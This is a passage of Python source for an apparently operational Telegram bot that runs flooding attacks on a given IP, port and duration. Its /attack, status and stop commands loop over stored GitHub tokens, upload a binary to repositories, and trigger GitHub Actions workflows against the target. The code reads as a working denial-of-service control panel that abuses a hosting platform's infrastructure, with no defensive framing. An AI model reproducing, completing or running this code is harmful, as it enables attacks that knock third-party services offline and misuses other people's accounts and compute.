for token in tokens:
        if upload_binary_to_repo(token, binary_content):
            success_count += 1
        else:
            failed_count += 1
    
    await update.message.reply_text(
        f"✅ Upload completed!\nSuccess: {success_count}\nFailed: {failed_count}"
    )

async def start_attack(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_authorized(update.effective_user.id):
        await update.message.reply_text("❌ You are not authorized to use this bot!")
        return
    
    if len(context.args) != 3:
        await update.message.reply_text("❌ Usage: /attack IP PORT TIME")
        return
    
    ip, port, attack_time = context.args
    tokens = load_tokens()
    
    if not tokens:
        await update.message.reply_text("❌ No GitHub tokens added! Use /token first.")
        return
    
    await update.message.reply_text("🔄 Starting attack...")
    
    success_count = 0
    failed_count = 0
    job_id = str(int(time.time()))
    jobs = load_jobs()
    
   
    jobs[job_id] = {
        'ip': ip,
        'port': port,
        'time': attack_time,
        'start_time': time.time(),
        'tokens_used': [],
        'status': 'running'
    }
    
    for token in tokens:
        try:
            g = Github(token)
            user = g.get_user()
            
            if update_workflow_and_trigger(token, ip, port, attack_time):
                success_count += 1
                jobs[job_id]['tokens_used'].append(user.login)
            else:
                failed_count += 1
                
        except Exception as e:
            failed_count += 1
            print(f"Attack error: {e}")
    
    jobs[job_id]['success_count'] = success_count
    save_jobs(jobs)
    
    await update.message.reply_text(
        f"🎯 Attack launched!\nTarget: {ip}:{port}\nTime: {attack_time}s\n"
        f"✅ Successful: {success_count}\n❌ Failed: {failed_count}\n"
        f"📊 Job ID: {job_id}"
    )
    
    
    if success_count > 0:
        asyncio.create_task(monitor_job_completion(job_id, update.message.chat_id))

async def check_status(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_authorized(update.effective_user.id):
        await update.message.reply_text("❌ You are not authorized to use this bot!")
        return
    
    running, completed = get_all_workflows_status()
    jobs = load_jobs()
    
    active_jobs = 0
    for job_id, job_info in jobs.items():
        if job_info.get('status') == 'running':
            active_jobs += 1
    
    status_message = f"📊 WORKFLOW STATUS:\n\n"
    status_message += f"🟢 Running Workflows: {running}\n"
    status_message += f"✅ Completed Workflows: {completed}\n"
    status_message += f"🔥 Active Jobs: {active_jobs}\n"
    status_message += f"🔑 Total Tokens: {len(load_tokens())}\n\n"
    
    if running == 0 and active_jobs > 0:
        status_message += "⚠️ All workflows completed! You can start new attack.\n"
    elif running > 0:
        status_message += "🎯 Attacks are running...\n"
    else:
        status_message += "💤 No active attacks\n"
    
    await update.message.reply_text(status_message)

async def stop_attacks(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_authorized(update.effective_user.id):
        await update.message.reply_text("❌ You are not authorized to use this bot!")
        return
    
    await update.message.reply_text("🛑 Stopping all attacks...")
    
   
    cancelled_count = cancel_all_workflows()
    
  
    jobs = load_jobs()
    stopped_jobs = 0
    for job_id, job_info in jobs.items():
        if job_info.get('status') == 'running':
            jobs[job_id]['status'] = 'stopped'
            stopped_jobs += 1
    
    save_jobs(jobs)
    
    await update.message.reply_text(
        f"✅ ALL ATTACKS STOPPED!\n\n"
        f"🛑 Cancelled Workflows: {cancelled_count}\n"
        f"📊 Stopped Jobs: {stopped_jobs}\n\n"
        f"🚀 You can start new attack now!"
    )
